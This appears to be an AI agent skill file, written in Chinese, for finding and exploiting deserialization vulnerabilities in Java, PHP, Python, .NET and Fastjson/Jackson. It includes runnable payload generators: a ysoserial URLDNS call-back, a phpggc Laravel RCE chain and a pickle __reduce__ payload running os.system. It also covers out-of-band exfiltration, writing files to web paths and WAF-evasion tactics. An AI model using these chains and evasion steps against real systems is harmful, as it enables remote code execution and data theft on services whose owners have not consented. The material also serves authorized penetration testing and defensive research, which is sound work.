---
name: rift-deser
description: 反序列化：Java/PHP/Python/.NET/Node 反序列化入口识别与利用。参数、Cookie 或隐藏字段出现序列化特征（rO0AB、O:、\x80、ViewState）时。不用：纯 JSON 接口、白盒源码审计。
metadata:
  author: wzzbl
  parent: rift-web
  tags: [rift, leaf, rift-web]
  keys: ["反序列化", "deserialization", "ysoserial", "phpggc", "pickle", "ViewState"]
---

# rift-deser · 反序列化

Java/PHP/Python/.NET/Node 反序列化入口识别与利用。

**父技能**：`rift-web`　｜　**关键词**：反序列化、deserialization、ysoserial、phpggc、pickle、ViewState

## 作业四步

1. **定位** —— 先认格式：魔术字节、Content-Type、错误堆栈，确定是哪门语言。
2. **最小动作** —— 先打无损探针（URLDNS / DNSLog）确认可达，再按依赖选 gadget；失败换链不换目标。
3. **判定** —— 交入口、payload 生成命令、回连或命令证据、依赖版本与失败链。
4. **换路** —— 主路两三次没有增量就换入口：换工具 / 换参数 / 换编码 / 换面；把排除项写进结论。

## 决策表

| 特征 | 语言 / 形态 | 先做什么 |
| --- | --- | --- |
| `rO0AB` / `aced0005` | Java 原生序列化 | URLDNS 探针 → gadget 链 |
| `O:4:"…"` / `a:N:{` | PHP serialize | 找 POP 链或 Phar 触发点 |
| Base64 后 `\x80` / `cos\n` | Python pickle | `__reduce__` 回显 / 写文件 |
| `H4sIAAAA` | gzip+base64（Java 常见） | 解压后再判 |
| `__VIEWSTATE` | .NET ViewState | 找 machineKey / 已知密钥 |
| `{"@type":…}` / `["类名",{}]` | Fastjson / Jackson | 版本 → payload |

## 最小可执行串

```bash
# Java：先确认能出网（无损）
java -jar ysoserial.jar URLDNS "http://OAST_DOMAIN/x" | base64 -w0

# PHP：生成 POP 链
phpggc -b Laravel/RCE1 system id

# Python：pickle 回显
python - <<'PY'
import pickle, base64, os
class P:
    def __reduce__(self): return (os.system, ("id",))
print(base64.b64encode(pickle.dumps(P(), protocol=2)).decode())
PY
```

## 判据

- `hit`：OAST 收到 DNS/HTTP 回连（证明反序列化执行），或命令输出进入响应
- 盲利用：回连只证明执行；数据用外带或写 Web 可访问路径
- 假点：只是 base64 编码的普通 JSON；服务端未反序列化（改字段无反应）
- RCE 与"链可用"分开写：链跑通但被 WAF/版本拦，仍是 `unverified`

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| URLDNS 无回连 | 入口可能不解序列化，或类过滤；换入口（Cookie/Header/文件） |
| 链执行但无回显 | 写文件到 Web 路径、OAST 外带、延时盲判 |
| 版本不匹配 | 按依赖版本换 gadget（CommonsCollections / Beanutils / Spring） |
| 被 WAF 拦 | 分块、压缩、编码、换 Content-Type；记录拦截特征 |

## 参数

| 占位符 | 含义 |
| --- | --- |
| `TARGET` | 目标地址或主机（fixture） |
| `ENDPOINT` | 接口路径 |
| `PARAM` | 参数名 |
| `OAST_DOMAIN` | 带外域名 |
| `PAYLOAD` | 载荷 |

## 引用

正文只留决策与判据；细节按需 Read，不进常驻上下文。

- `references/java.md`
- `references/php-dotnet.md`

## 交付

可执行产物 + 判据：命令/请求可复现，命中与假点各给一条。

当前:对象 / 结果 / 下一步
